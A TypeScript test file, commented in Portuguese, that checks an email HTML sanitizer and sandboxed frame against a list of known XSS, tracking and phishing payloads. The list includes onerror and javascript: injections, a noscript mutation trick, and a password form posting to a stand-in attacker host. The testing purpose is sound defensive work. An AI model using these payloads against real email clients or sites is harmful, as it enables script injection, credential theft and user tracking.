/**
 * Corpo de e-mail hostil: cada carga abaixo é uma técnica conhecida de XSS, rastreamento ou
 * phishing dentro do HTML (OWASP XSS Filter Evasion Cheat Sheet e casos reais). Nenhuma pode
 * sobrar executável, navegável ou carregando recurso externo quando as imagens estão bloqueadas.
 */
import { act } from 'react';
import { createRoot } from 'react-dom/client';
import { SafeHtmlFrame } from './safe-html-frame';
import { sanitizeEmailHtml } from './sanitize-html';

(globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }).IS_REACT_ACT_ENVIRONMENT = true;

const PAYLOADS: Record<string, string> = {
  'script direto': '<script>alert(1)</script>',
  'evento em imagem': '<img src=x onerror=alert(1)>',
  'evento em svg': '<svg onload=alert(1)></svg>',
  'link javascript': '<a href="javascript:alert(1)">clique</a>',
  'link javascript com tab': '<a href="jav&#x09;ascript:alert(1)">clique</a>',
  'link de phishing em SVG': '<svg><a href="https://golpe.example/login"><text y="20">Banco</text></a></svg>',
  'xlink em SVG': '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
  'href em MathML': '<math><mi href="javascript:alert(1)">x</mi></math>',
  'imagem SVG externa': '<svg><image href="https://rastreio.example/p.gif"/></svg>',
  'use externo': '<svg><use href="https://golpe.example/s.svg#x"/></svg>',
  'animate muda href':
    '<svg><a><animate attributeName="href" to="javascript:alert(1)"/><text>x</text></a></svg>',
  foreignObject: '<svg><foreignObject><iframe src="https://golpe.example"></iframe></foreignObject></svg>',
  'iframe srcdoc': '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
  'object e embed':
    '<object data="https://golpe.example/x.swf"></object><embed src="https://golpe.example/x.swf">',
  'formulário de senha':
    '<form action="https://golpe.example/roubar"><input name="senha" type="password"><button>Entrar</button></form>',
  'meta refresh': '<meta http-equiv="refresh" content="0;url=https://golpe.example">',
  base: '<base href="https://golpe.example/">',
  'link stylesheet': '<link rel="stylesheet" href="https://golpe.example/x.css">',
  'css import e fundo':
    '<style>@import url(https://rastreio.example/x.css); body{background:url(https://rastreio.example/t.gif)}</style>',
  'css inline com //': `<div style="background-image:url('//rastreio.example/t.gif')">x</div>`,
  srcset: '<img srcset="https://rastreio.example/1.png 1x">',
  'fundo de tabela': '<table background="https://rastreio.example/bg.gif"><tr><td>x</td></tr></table>',
  'fecha style': '<style>p{}</style ><script>alert(1)</script>',
  'noscript mutação': '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  template: '<template><img src=x onerror=alert(1)></template>',
  'vídeo com poster': '<video poster="https://rastreio.example/p.jpg"></video>',
  'ping de rastreio': '<a href="https://loja.example" ping="https://rastreio.example/p">loja</a>',
  formaction: '<button formaction="javascript:alert(1)">x</button>',
};

function check(html: string) {
  const out = sanitizeEmailHtml(html, { allowRemoteImages: false });
  const doc = new DOMParser().parseFromString(out, 'text/html');
  const problems: string[] = [];
  doc
    .querySelectorAll(
      'script,iframe,object,embed,form,input,base,link,template,foreignObject,use,animate,set',
    )
    .forEach((el) => problems.push(`elemento ${el.localName}`));
  // Só as duas metas que o próprio sanitizador coloca (charset e CSP) podem existir.
  doc.querySelectorAll('meta').forEach((m) => {
    const csp = m.getAttribute('http-equiv')?.toLowerCase() === 'content-security-policy';
    if (!csp && !m.hasAttribute('charset')) problems.push('meta');
  });
  if (doc.querySelectorAll('meta').length > 2) problems.push('meta a mais');
  doc.querySelectorAll('*').forEach((el) => {
    for (const attr of Array.from(el.attributes)) {
      const name = attr.name.toLowerCase();
      if (name.startsWith('on')) problems.push(`evento ${name} em ${el.localName}`);
      if (
        name === 'href' ||
        name === 'xlink:href' ||
        name === 'ping' ||
        name === 'formaction' ||
        name === 'srcset'
      )
        problems.push(`${name} em ${el.localName}`);
      if (/^\s*(java|vb)script:/i.test(attr.value)) problems.push(`javascript em ${name}`);
      if (
        /(https?:)?\/\/(rastreio|golpe)\.example/.test(attr.value) &&
        !name.startsWith('data-') &&
        name !== 'title'
      )
        problems.push(`recurso externo em ${name}`);
    }
  });
  doc.querySelectorAll('style').forEach((s) => {
    if (/(rastreio|golpe)\.example/.test(s.textContent ?? '')) problems.push('recurso externo no CSS');
  });
  return { out, problems };
}

describe('HTML de e-mail hostil', () => {
  for (const [name, payload] of Object.entries(PAYLOADS)) {
    it(`neutraliza: ${name}`, () => {
      expect(check(`<p>Olá</p>${payload}<p>fim</p>`).problems).toEqual([]);
    });
  }

  it('o destino do link em SVG continua visível para conferência (title/data-href)', () => {
    const { out } = check(PAYLOADS['link de phishing em SVG']!);
    expect(out).toContain('data-href="https://golpe.example/login"');
    expect(out).toContain('Destino real: https://golpe.example/login');
  });

  it('a CSP do quadro bloqueia rede e scripts; imagens externas só por https e só se permitido', () => {
    const blocked = sanitizeEmailHtml('<p>x</p>', { allowRemoteImages: false });
    expect(blocked).toContain("default-src 'none'");
    expect(blocked).toContain('img-src data:;');
    const allowed = sanitizeEmailHtml('<p>x</p>', { allowRemoteImages: true });
    expect(allowed).toContain('img-src data: https:;');
    expect(allowed).not.toContain('http:;');
  });

  it('o quadro do e-mail nunca permite scripts, formulários, pop-ups ou navegação da página', async () => {
    const el = document.createElement('div');
    document.body.appendChild(el);
    const root = createRoot(el);
    await act(async () => root.render(<SafeHtmlFrame html="<p>oi</p>" allowRemoteImages={false} />));
    const frame = el.querySelector('iframe')!;
    expect(frame.getAttribute('sandbox')).toBe('allow-same-origin');
    expect(frame.getAttribute('referrerpolicy')).toBe('no-referrer');
    await act(async () => root.unmount());
    el.remove();
  });
});
